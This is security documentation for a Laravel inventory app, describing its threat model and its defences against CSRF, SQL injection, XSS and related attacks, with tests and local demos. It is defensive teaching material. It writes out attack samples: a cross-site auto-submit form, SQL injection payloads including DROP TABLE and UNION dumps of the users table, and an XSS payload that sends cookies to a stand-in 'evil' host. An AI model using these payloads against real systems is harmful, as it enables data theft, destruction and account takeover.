# Simple Stock Track — Security Documentation

This document explains **what could go wrong**, **how an attacker would do it**, **how Laravel (and this project) stops it**, and **how we prove it works**.

| Part | Contents |
| :--- | :--- |
| [1. Threat model](#1-threat-model) | Assets, who attacks, where they get in, full threat register with risk ratings |
| [2. CSRF](#2-csrf--cross-site-request-forgery) | How the attack works, a vulnerable example, how Laravel prevents it, tests |
| [3. SQL injection](#3-sql-injection) | How the attack works, vulnerable vs. safe code, how Laravel prevents it, tests |
| [4. Other threats](#4-other-threats-and-their-controls) | XSS, access control, brute force, tokens, race conditions, uploads, headers |
| [5. Verify it yourself](#5-verify-it-yourself) | Test commands and manual attack demos |
| [6. Residual risks](#6-residual-risks-and-recommendations) | What is *not* fixed yet, stated honestly |
| [7. Production checklist](#7-production-checklist) | Settings that must be right when deployed |

---

## 1. Threat Model

Threat modelling means finding the ways the system can be attacked **before** an attacker does, then deciding what to do about each one. Method used: **STRIDE** (Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege) applied to the data-flow below, and every threat is rated by **likelihood × impact**.

### 1.1 What we are protecting (assets)

| Asset | Why it matters |
| :--- | :--- |
| Owner account / session / API token | Full control of the business data and staff |
| Stock quantities and the stock-movement ledger | The audit trail; tampering hides theft |
| Prices and product catalogue | Fraud, sabotage |
| User data (names, e-mails, password hashes) | Privacy; account takeover |
| Secrets (`APP_KEY`, DB password, Cloudinary / mail / exchange-rate keys) | Whoever holds them can impersonate the system |
| Availability | A shop that cannot see its stock cannot trade |

### 1.2 Who might attack (actors)

| Actor | Capability | Typical goal |
| :--- | :--- | :--- |
| **Anonymous internet user** | Can send any HTTP request to public URLs | Guess passwords, inject SQL, find open endpoints |
| **Malicious website** | Can make a *logged-in victim's browser* send requests | CSRF, clickjacking |
| **Malicious / curious staff member** | Has a valid staff login | Read or change what only the owner may, hide stock theft |
| **Stolen device / leaked token holder** | Holds a valid session cookie or API token | Act as the victim |
| **Careless insider / misconfiguration** | Pushes secrets to Git, leaves `APP_DEBUG=true` | (accidental) disclosure |

### 1.3 Data-flow and trust boundaries

```
                    TRUST BOUNDARY 1 (the internet)                 TRUST BOUNDARY 2 (our server)
                                  │                                          │
 Owner / Staff browser ──HTTPS──► │ ► Web middleware ─► Livewire component ──┤► Policy ─► Eloquent ─► MySQL
   (session cookie + CSRF token)  │   (session, CSRF,    (validates input)   │             (PDO bound
                                  │    auth, headers)                        │              parameters)
 Mobile app / Postman ──HTTPS───► │ ► API middleware ──► API controller ─────┤
   (Bearer token, no cookie)      │   (throttle, Sanctum,  (validates input) │
                                  │    abilities, active)                    │
 Malicious website ──(victim's    │                                          │
   browser, cookies attached)───► │ ► must be stopped by CSRF + SameSite     │
                                  │                                          │
                                  │                       Outbound ──► Cloudinary, ExchangeRate API, SMTP
```

**Rule applied everywhere:** *anything that crosses boundary 1 is untrusted* — form fields, query strings, JSON bodies, headers, URL segments, uploaded files, and Livewire component state sent back by the browser.

### 1.4 Entry points (attack surface)

| Entry point | Auth | Input an attacker controls |
| :--- | :--- | :--- |
| `POST /login`, `/register`, `/forgot-password` (Fortify) | none | e-mail, password, name |
| `GET/POST /staff/activate/{token}` | single-use token | token in URL, new password |
| `POST /livewire/update` (every Livewire page) | session + CSRF | component state, search text, form fields, file uploads |
| `GET /products/{product}/image` | session | product id in URL |
| `POST /api/login` | none (rate limited) | e-mail, password, device name |
| `GET/POST/PUT/DELETE /api/*` | Bearer token | query string (`search`, `category_id`, `per_page`), JSON bodies, URL ids |

### 1.5 Threat register

**Risk = Likelihood (L) × Impact (I)**, each rated Low / Medium / High. "Residual" is the risk **after** the mitigation.

| ID | STRIDE | Threat | How it could happen | L | I | Mitigation in this project | Residual |
| :-- | :--- | :--- | :--- | :-: | :-: | :--- | :-: |
| T1 | **T**ampering / **I**nfo | **SQL injection** | Attacker types `' OR 1=1 --` or `'; DROP TABLE products; --` in a search box or API parameter; if the app pastes it into SQL, the database executes it | H | H | Eloquent / PDO **bound parameters**, central `Search` helper, no concatenated SQL, validated/typed inputs (§3) | **Low** |
| T2 | **T**ampering / **E**oP | **CSRF** | Victim, logged in, opens an attacker's page that silently submits a form to our site; the browser attaches the session cookie so the request looks genuine | M | H | CSRF token on every state-changing web request (`VerifyCsrfToken`), `SameSite=Lax` + `HttpOnly` cookie, no state change on GET, API uses Bearer tokens not cookies (§2) | **Low** |
| T3 | **T**ampering | **XSS** (stored/reflected) | Product name `<script>…</script>` saved, later runs in the owner's browser and steals data or performs actions | M | H | Blade `{{ }}` escaping, Livewire escaping, input validation, CSP, `HttpOnly` cookie | **Low** |
| T4 | **S**poofing | **Brute-force / credential stuffing** | Script tries thousands of passwords against `/login` or `/api/login` | H | H | 5/min per e-mail+IP and 20/min per IP on API login; web login limited 5/min; identical `401` for unknown e-mail / wrong password / inactive account | **Low–Med** (no 2FA) |
| T5 | **E**oP | **Broken access control** | Staff calls owner URLs or API endpoints, edits an id in the URL, or sends `role=owner` in a request | H | H | Route middleware (`EnsureOwner`), **Policies**, **token abilities**, `role` never read from input, `is_active` checked on every request | **Low** |
| T6 | **S**poofing | **Stolen / leaked API token** | Token pasted in a log, URL, or on a lost phone | M | H | Hashed storage, `sst_` prefix (secret scanners), expiry, max 10 per user, revoked on logout / password change / deactivation, never accepted in the query string | **Low–Med** |
| T7 | **T**ampering | **Race condition → negative stock** | Two staff sell the last unit at the same instant | M | M | `DB::transaction` + `lockForUpdate()` in `StockService`; validation | **Low** |
| T8 | **T**ampering / **D**oS | **Malicious upload** | Non-image or enormous file uploaded as a product picture | M | M | `image` + `max:2048` validation, files served with their stored image MIME type, `nosniff` | **Low** |
| T9 | **I**nfo disclosure | **Information leakage** | `APP_DEBUG=true` in production shows stack traces and env values; secrets committed to Git; passwords e-mailed | M | H | `.env` git-ignored, debug off in production (checklist §7), JSON-only API errors, invitation link instead of an e-mailed password, hidden model attributes | **Med** (history may hold old secrets — §6) |
| T10 | **T**ampering | **Clickjacking / MIME sniffing** | Our site embedded in an invisible `<iframe>` so the victim "clicks" Delete | L | M | `X-Frame-Options`, CSP `frame-ancestors`, `X-Content-Type-Options` (`SecurityHeaders` middleware) | **Low** |
| T11 | **D**oS | **Request flooding / huge pages** | Bot hammers the API; `per_page=1000000` | M | M | `throttle:api` (120/min per user), `per_page` capped at 100, search term capped at 100 chars | **Low–Med** |
| T12 | **R**epudiation | **Denying an action** ("I never removed that stock") | Staff alters or deletes stock history | M | M | Every stock movement is a ledger row with the acting user's id; no UI/API to edit or delete movements; products are soft-deleted; the foreign key is `RESTRICT` so force-deleting a product cannot silently erase its history | **Low** |
| T13 | **S**poofing | **Open self-registration** | Anyone on the internet creates a (staff) account | H | M | New users are always `staff` (least privilege) — but registration is still open (§6) | **Med** |
| T14 | **I**nfo disclosure | **Eavesdropping on traffic** | Credentials sent over plain HTTP | M | H | HTTPS-only in production (`forceScheme`), HSTS, `Secure` cookie (§7) | **Low** |
| T15 | **T**ampering | **Vulnerable dependencies** | Known CVE in a Composer/NPM package | M | H | `composer audit` / `npm audit`, lock files, framework kept on supported 12.x | **Med** (needs regular runs) |

### 1.6 Prioritisation

Highest-priority threats (**High likelihood × High impact**): T1 SQL injection, T4 brute force, T5 broken access control. Next (**Medium × High**): T2 CSRF, T3 XSS, T6 token theft, T9 leakage, T14 eavesdropping. Sections 2 and 3 treat the two threats the review asked about (CSRF and SQL injection) in full; section 4 covers the rest.

---

## 2. CSRF — Cross-Site Request Forgery

### 2.1 What it is

CSRF makes a victim's **own browser** perform an action on a site where they are already logged in, **without their knowledge or consent**. The attacker never sees the victim's password or cookie; they only need the victim to visit a page the attacker controls.

### 2.2 How the attack works

The root cause is that **browsers attach cookies automatically** to every request sent to a site, *no matter which page triggered that request*.

```
1. Owner logs in to  https://stock.example.com        → browser stores the session cookie
2. Owner (still logged in) opens  https://evil.example/free-prizes
3. That page contains a hidden, auto-submitting form:

      <form id="f" action="https://stock.example.com/staff" method="POST">
        <input name="name"  value="Mallory">
        <input name="email" value="mallory@evil.example">
      </form>
      <script>document.getElementById('f').submit()</script>

4. The browser sends  POST /staff  and ATTACHES the owner's session cookie.
5. If the server only checks "is there a valid session?" it creates the account.
   The owner sees nothing. The attacker now has a login.
```

Other actions an attacker could force the same way: delete a product, change a price, remove stock, deactivate a user.

### 2.3 A vulnerable example (what NOT to build)

```php
// ❌ VULNERABLE: authentication is checked, but nothing proves the request came from OUR page.
Route::post('/staff', function (Request $request) {
    User::create($request->only('name', 'email'));   // runs for any request carrying the cookie
})->middleware('auth')->withoutMiddleware(\Illuminate\Foundation\Http\Middleware\VerifyCsrfToken::class);

// ❌ Also vulnerable: changing state on GET. An attacker only needs <img src="https://stock.example.com/products/5/delete">
Route::get('/products/{id}/delete', fn ($id) => Product::destroy($id))->middleware('auth');
```

### 2.4 How Laravel prevents it

Laravel adds a **secret, per-session CSRF token** that the attacker's page cannot know or read (the browser's same-origin policy forbids it). Every state-changing request (`POST`, `PUT`, `PATCH`, `DELETE`) must carry that token; if it is missing or wrong, Laravel answers **`419 Page Expired`** and the action never runs.

| Layer | What it does | Where in this project |
| :--- | :--- | :--- |
| **`VerifyCsrfToken` / `ValidateCsrfToken` middleware** | Compares the token in the request with the one in the session (constant-time). Part of Laravel's default `web` middleware group. | Automatic for everything in `routes/web.php` — not disabled anywhere, and no routes are in the `$except` list |
| **`@csrf` Blade directive** | Puts `<input type="hidden" name="_token" value="…">` in every HTML form | `login`, `register`, `forgot-password`, `reset-password`, `activate-account`, `two-factor-challenge`, `confirm-password`, logout forms in `navigation-menu.blade.php` |
| **`<meta name="csrf-token">`** | Lets JavaScript read the token and send it as `X-CSRF-TOKEN` header | `layouts/app.blade.php`, `layouts/guest.blade.php` |
| **Livewire** | Every component update (`POST /livewire/update`) automatically sends the token; without it → 419 | all pages under `app/Livewire` |
| **`SameSite=Lax` session cookie** | Modern browsers do not send the cookie on cross-site `POST` requests at all — a second, independent defence | `config/session.php` (`same_site => 'lax'`) |
| **`HttpOnly` session cookie** | JavaScript (e.g. injected XSS) cannot read the cookie | `config/session.php` (`http_only => true`) |
| **HTTP verbs used correctly** | Nothing that changes data is reachable with `GET`, so `<img src>` tricks do nothing | `routes/web.php` (GET only renders pages) |
| **Bearer tokens for the API** | `/api/*` ignores cookies entirely. A forged cross-site request has no `Authorization` header, so it is a plain `401` | `routes/api.php`, `RequireApiToken` |

The safe version of the form from §2.3:

```blade
{{-- ✅ SAFE: @csrf adds the token; VerifyCsrfToken (enabled by default) rejects the request without it --}}
<form method="POST" action="{{ route('staff.activate.store', $token) }}">
    @csrf
    <input type="password" name="password">
    <button>Activate</button>
</form>
```

```js
// ✅ SAFE for custom fetch/AJAX calls: send the token from the meta tag
fetch('/some-endpoint', {
  method: 'POST',
  headers: { 'X-CSRF-TOKEN': document.querySelector('meta[name="csrf-token"]').content },
});
```

**Rules to keep it safe:** never add routes to the CSRF `$except` list "to make something work"; never change data on `GET`; keep the `web` middleware group on every browser-facing route; keep `SameSite` at `lax` or `strict`.

### 2.5 The same request, before and after

| | Forged request from `evil.example` |
| :--- | :--- |
| Without CSRF protection | `POST /staff` → `302` — account created, owner never knew |
| With Laravel CSRF protection (this project) | `POST /staff` → **`419 Page Expired`** — nothing happens |
| Even if the token check were bypassed | `SameSite=Lax` stops the browser sending the cookie → `401/302 login` |

### 2.6 Proof — automated tests (`tests/Feature/WebSecurityTest.php`)

Laravel disables CSRF checks while testing; these tests swap the real middleware back in so the protection is genuinely exercised.

| Test | Proves |
| :--- | :--- |
| `a forged post without a token is rejected with 419` | A cross-site `POST` with a valid session but no token fails; the victim stays logged in |
| `a wrong csrf token is rejected` | A guessed token is not enough |
| `the correct csrf token is accepted in a form field or header` | Legitimate requests (`_token` field and `X-CSRF-TOKEN` header) still work |
| `the login and invitation forms are also csrf protected` | `/login`, `/staff/activate/{token}`, `/livewire/update` all return 419 without a token |
| `every html form contains a csrf token` | The login page renders `_token` and the `csrf-token` meta tag |
| `state changing routes do not accept get` | `GET /logout` is `405` |
| `session cookie is http only and same site lax` | Cookie flags are configured |
| `the token api is not exposed to csrf because it ignores cookies` | A logged-in browser session cannot call the API |

---

## 3. SQL Injection

### 3.1 What it is

SQL injection happens when **user input becomes part of the SQL command text**. The database cannot tell the developer's SQL from the attacker's, so it runs both. Consequences: reading every table (including password hashes), changing or deleting data, bypassing login.

### 3.2 How the attack works

Imagine a product search written the unsafe way:

```php
// ❌ VULNERABLE: the user's text is glued into the SQL string
$term = $request->query('search');
$rows = DB::select("SELECT * FROM products WHERE name LIKE '%$term%'");
```

| What the attacker types | SQL the database actually receives | Effect |
| :--- | :--- | :--- |
| `hammer` | `… WHERE name LIKE '%hammer%'` | Normal search |
| `' OR '1'='1` | `… WHERE name LIKE '%' OR '1'='1%'` | Condition is always true → **every row returned** |
| `'; DROP TABLE products; --` | `… LIKE '%'; DROP TABLE products; --%'` | **Deletes the table** (second statement; `--` comments out the rest) |
| `' UNION SELECT id,email,password,1,1,1,1,1,1 FROM users --` | `… LIKE '%' UNION SELECT id,email,password,… FROM users --%'` | **Dumps the users table** into the product list |

More ways the same flaw appears: login checks (`WHERE email='$e' AND password='$p'` with `' OR 1=1 --`), `ORDER BY $column`, `WHERE id = $id` (`?id=1 OR 1=1`), and raw `whereRaw("... $value")`.

### 3.3 How Laravel prevents it

Laravel's query builder and Eloquent use **PDO prepared statements with bound parameters**. The SQL *text* and the *data* travel to the database separately:

```php
// ✅ SAFE: the SQL text is fixed and contains a placeholder "?"; the input is sent as DATA only
Product::where('name', 'like', '%' . $term . '%')->get();
// SQL sent:   select * from products where name like ?
// Bindings:   ["%' OR '1'='1%"]          ← treated as a string to look for, never as SQL
```

Because the database has already parsed the statement before it receives the value, nothing in the value can change the structure of the query. `'; DROP TABLE products; --` simply finds no product with that name.

#### Safe vs. unsafe in Laravel

| ✅ Safe (bound) | ❌ Unsafe (concatenated) |
| :--- | :--- |
| `Product::where('sku', $sku)->first()` | `DB::select("select * from products where sku = '$sku'")` |
| `DB::select('select * from products where id = ?', [$id])` | `DB::statement("delete from products where id = $id")` |
| `->whereRaw('quantity < ?', [$limit])` | `->whereRaw("quantity < $limit")` |
| `->orderBy($allowedColumns[$input] ?? 'name')` (whitelist) | `->orderBy($request->sort)` / `->orderByRaw($request->sort)` |
| `User::where('email', $email)->first()` | `DB::select("... email = '" . $email . "' AND password = '" . $pw . "'")` |

**Important limits of bound parameters** — they protect *values*, not *identifiers*: column names, table names and `ORDER BY` directions cannot be bound, so they must come from code or a **whitelist**, never straight from a request.

### 3.4 What this project does

1. **No concatenated SQL anywhere.** Every query uses Eloquent/Query Builder bindings. The only raw SQL is a constant (`SUM(selling_price * quantity)` on the dashboard and constants inside a data-copying migration) — no user input reaches it.
2. **One central search helper, `App\Support\Search`**, used by `Product`, `Category`, `User` and `Supplier` search scopes:
   ```php
   // app/Support/Search.php (simplified)
   $query->whereRaw('`name` LIKE ? ESCAPE \'!\'', [ '%' . Search::escapeLike($term) . '%' ]);
   ```
   - The term is a **bound parameter** (SQL injection impossible).
   - `%` and `_` typed by the user are **escaped**, so they match literally (`%%%%` cannot force a slow, match-everything scan — this closes a denial-of-service/data-exposure trick that bound parameters alone do not stop).
   - Input is cast to a string and **capped at 100 characters**; `?search[]=a` (an array) no longer causes a server error.
   - The column name is written in code (`'name'`, `'sku'`, `'email'`), never taken from the request.
3. **Typed route model binding** — `/api/products/{product}`: a URL like `/api/products/1%20OR%201=1` is looked up as one bound value, finds nothing, and returns `404`.
4. **Validation before queries** — form requests/Livewire `rules()` constrain type, length and format of input (`exists:`, `integer`, `max:`).
5. **Mass-assignment protection** — models declare `$fillable`, and code always passes explicit fields (e.g. `InviteStaff` hard-codes `role => 'staff'`; registration passes only name / e-mail / password). `role` and `is_active` *are* fillable on `User` (the invitation code needs that), so **never** write `User::create($request->all())`.
6. **Least-privilege database account** (deployment): the app's MySQL user should have only the rights it needs on its own schema (no `FILE`, no `SUPER`, no access to other databases), which limits the damage if a bug ever slipped through.

### 3.5 Proof — automated tests (`tests/Feature/WebSecurityTest.php`)

| Test | Proves |
| :--- | :--- |
| `sql injection payloads in the api search …` (6 payloads: tautology, tautology + comment, `DROP TABLE`, `UNION SELECT`, double quote, backslash) | Each returns **0 rows** (not "everything", not an error); `products` and `users` tables and row counts are unchanged |
| `sql injection payloads in the web search box …` (same 6 payloads through the Livewire product list) | The browser UI path is equally safe |
| `the search text is sent as a binding never inside the sql text` | Reads Laravel's query log: the SQL contains `?`, never `DROP TABLE`; the payload is in the bindings array |
| `like wildcards typed by a user are matched literally` | `%` finds only the product containing a real `%`; `H%M` does not match `Hammer` |
| `array or oversized search input cannot crash the api` | `?search[]=…`, `?category_id[]=1` and a 5 000-character term all return `200` |
| `a malicious id in the url is a 404 not a query` | `/api/products/1 OR 1=1` → `404`, data intact |
| `other models search is injection safe too` | Supplier, Category and User search behave the same |

---

## 4. Other Threats and Their Controls

### 4.1 Cross-Site Scripting (XSS)

*Attack:* an attacker saves `<script>fetch('//evil/?c='+document.cookie)</script>` as a product name; when the owner views the list the script runs in *their* browser.
*Laravel defence:* Blade `{{ $value }}` and Livewire HTML-escape output (`<` becomes `&lt;`). **Never** use `{!! $value !!}` with user data. The only `{!! !!}` uses in the project output trusted content (static legal text, the Jetstream QR SVG, `$attributes` merging).
*Extra layers:* `HttpOnly` cookie (script cannot read it), `Content-Security-Policy` (restricts script sources; see §6 for its limits).
*Test:* `user supplied html is escaped when rendered`.

### 4.2 Broken access control / privilege escalation

Three independent checks must all agree: **route middleware** (`auth`, `EnsureOwner`, `auth:sanctum`) → **policy** (`ProductPolicy`, `CategoryPolicy`, `StockMovementPolicy`, `UserPolicy`, called with `$this->authorize()` in the state-changing Livewire actions and API controller methods) → **token ability** (`products:write`, `staff:manage`, …). The `role` is never read from a request. *Tests:* `AuthorizationTest`, `ApiSecurityTest`, `ApiTokenPermissionsTest`.

### 4.3 Brute force and credential stuffing

`RateLimiter` rules: web login 5/min per e-mail+IP (`FortifyServiceProvider`); API login 5/min per e-mail+IP **and** 20/min per IP (`AppServiceProvider`); invitation links 10–20/min. The API answers wrong password, unknown e-mail and inactive account with the **same** `401`, so attackers cannot discover which e-mails exist. Passwords are bcrypt-hashed; password rules come from `Password::default()`.

### 4.4 API tokens (Sanctum)

Tokens are random, shown once, stored only as SHA-256 hashes, prefixed `sst_`, expire (default 7 days, `SANCTUM_EXPIRATION`), capped at 10 per user, and revoked on logout, password change, deactivation or deletion. They are accepted **only** in the `Authorization` header, never in the URL (URLs end up in logs).

### 4.5 Race conditions and data integrity

`StockService` runs each movement inside `DB::transaction()` and loads the product with `lockForUpdate()`, so concurrent stock-outs are serialised and quantity can never go negative.

### 4.6 File uploads

Product images must pass `image` and `max:2048` validation; they are served with the stored image MIME type plus `X-Content-Type-Options: nosniff`, so an uploaded file cannot be executed as a script.

### 4.7 Security headers (`App\Http\Middleware\SecurityHeaders`, applied to web and API)

| Header | Value | Stops |
| :--- | :--- | :--- |
| `X-Frame-Options` | `SAMEORIGIN` | Clickjacking |
| `Content-Security-Policy` | `default-src 'self'`; `frame-ancestors 'self'`; `object-src 'none'`; `base-uri 'self'`; `form-action 'self'`; images only from self / Cloudinary | Injected script/frames/forms from other origins |
| `X-Content-Type-Options` | `nosniff` | MIME sniffing |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | URL leakage to other sites |
| `Permissions-Policy` | camera, microphone, geolocation, payment disabled | Abuse of browser features |
| `Strict-Transport-Security` | 1 year (HTTPS requests only) | Downgrade to HTTP |

*Tests:* `security headers are sent on web and api responses`, `hsts is only sent over https`.

---

## 5. Verify It Yourself

### 5.1 Automated

```bash
php artisan test --filter=WebSecurityTest     # CSRF, SQL injection, XSS, headers  (28 tests)
php artisan test                              # whole suite: 174 passed, 14 skipped
composer audit                                # known vulnerabilities in PHP dependencies
npm audit                                     # ... and in JavaScript dependencies
```

The 14 skipped tests are Jetstream's stock tests for features this project deliberately does not enable (e-mail verification, two-factor, teams, profile photos).

### 5.2 Manual attack demos (use a local/staging copy, never someone else's system)

**CSRF — forge a request, expect `419`:**
```bash
# No token, no cookie:
curl -i -X POST https://YOUR-APP/logout
# → HTTP/1.1 419  (Page Expired)
```

**SQL injection — send payloads, expect an empty list and a healthy database:**
```bash
TOKEN="<token from POST /api/login>"
curl -s -H "Authorization: Bearer $TOKEN" -H "Accept: application/json" \
  --get --data-urlencode "search=' OR 1=1 --" https://YOUR-APP/api/products
# → {"data":[], ...}      (a vulnerable app would return every product)

curl -s -H "Authorization: Bearer $TOKEN" \
  --get --data-urlencode "search='; DROP TABLE products; --" https://YOUR-APP/api/products
# → {"data":[], ...}      and /api/products still works afterwards
```

**Headers:** `curl -I https://YOUR-APP/login` → shows `X-Frame-Options`, `Content-Security-Policy`, `Strict-Transport-Security`, … or use browser DevTools → Network.

**Postman scenarios** for the API (401 / 403 / 422 / 429) are listed in `docs/REPORT.md` (API section).

---

## 6. Residual Risks and Recommendations

Being upfront about what is **not** solved:

| Risk | Why it matters | Recommendation |
| :--- | :--- | :--- |
| **Self-registration is enabled** | Anyone can create a *staff* account (never an owner) | Disable `Features::registration()` in `config/fortify.php`; staff already join by owner invitation |
| **Two-factor authentication is off** | A phished/guessed owner password is enough to take over | Enable `Features::twoFactorAuthentication()` (the DB columns already exist) |
| **CSP allows `'unsafe-inline'` / `'unsafe-eval'` for scripts** | Livewire/Alpine inject inline code; this weakens CSP's XSS protection (other directives still apply) | Move to a nonce-based CSP and Alpine's CSP build |
| **`trustProxies(at: '*')`** | Trusts forwarded headers from any client if the app is ever exposed without the proxy | Restrict to the hosting platform's proxy ranges |
| **Secrets in Git history** | If a key was ever committed, deleting it from the code does not remove it from history | Rotate the Cloudinary, mail and exchange-rate keys; consider `git filter-repo`; use a secret scanner |
| **Sessions not encrypted** (`SESSION_ENCRYPT=false`) | DB-stored sessions are readable by anyone with DB access | Set `SESSION_ENCRYPT=true` in production |
| **Dependency drift** | New CVEs appear continuously | Run `composer audit` / `npm audit` in CI and before each release |
| **No central security logging / alerting** | Attacks (many 419s, 429s, 403s) go unnoticed | Ship logs to a monitoring service; alert on spikes |

---

## 7. Production Checklist

- [ ] `APP_ENV=production`, **`APP_DEBUG=false`**, unique `APP_KEY`
- [ ] HTTPS only; `SESSION_SECURE_COOKIE=true`; `SESSION_SAME_SITE=lax` (or `strict`); `SESSION_ENCRYPT=true`
- [ ] `.env` never committed; secrets only in the host's variables
- [ ] Database user limited to the app schema (no admin rights)
- [ ] `php artisan migrate --force` runs on deploy; `config:cache`, `route:cache`, `view:cache`
- [ ] Demo seed accounts removed or passwords changed
- [ ] Self-registration disabled / 2FA enabled (if the business requires)
- [ ] `composer audit` and `npm audit` clean
- [ ] `php artisan test` green before every release
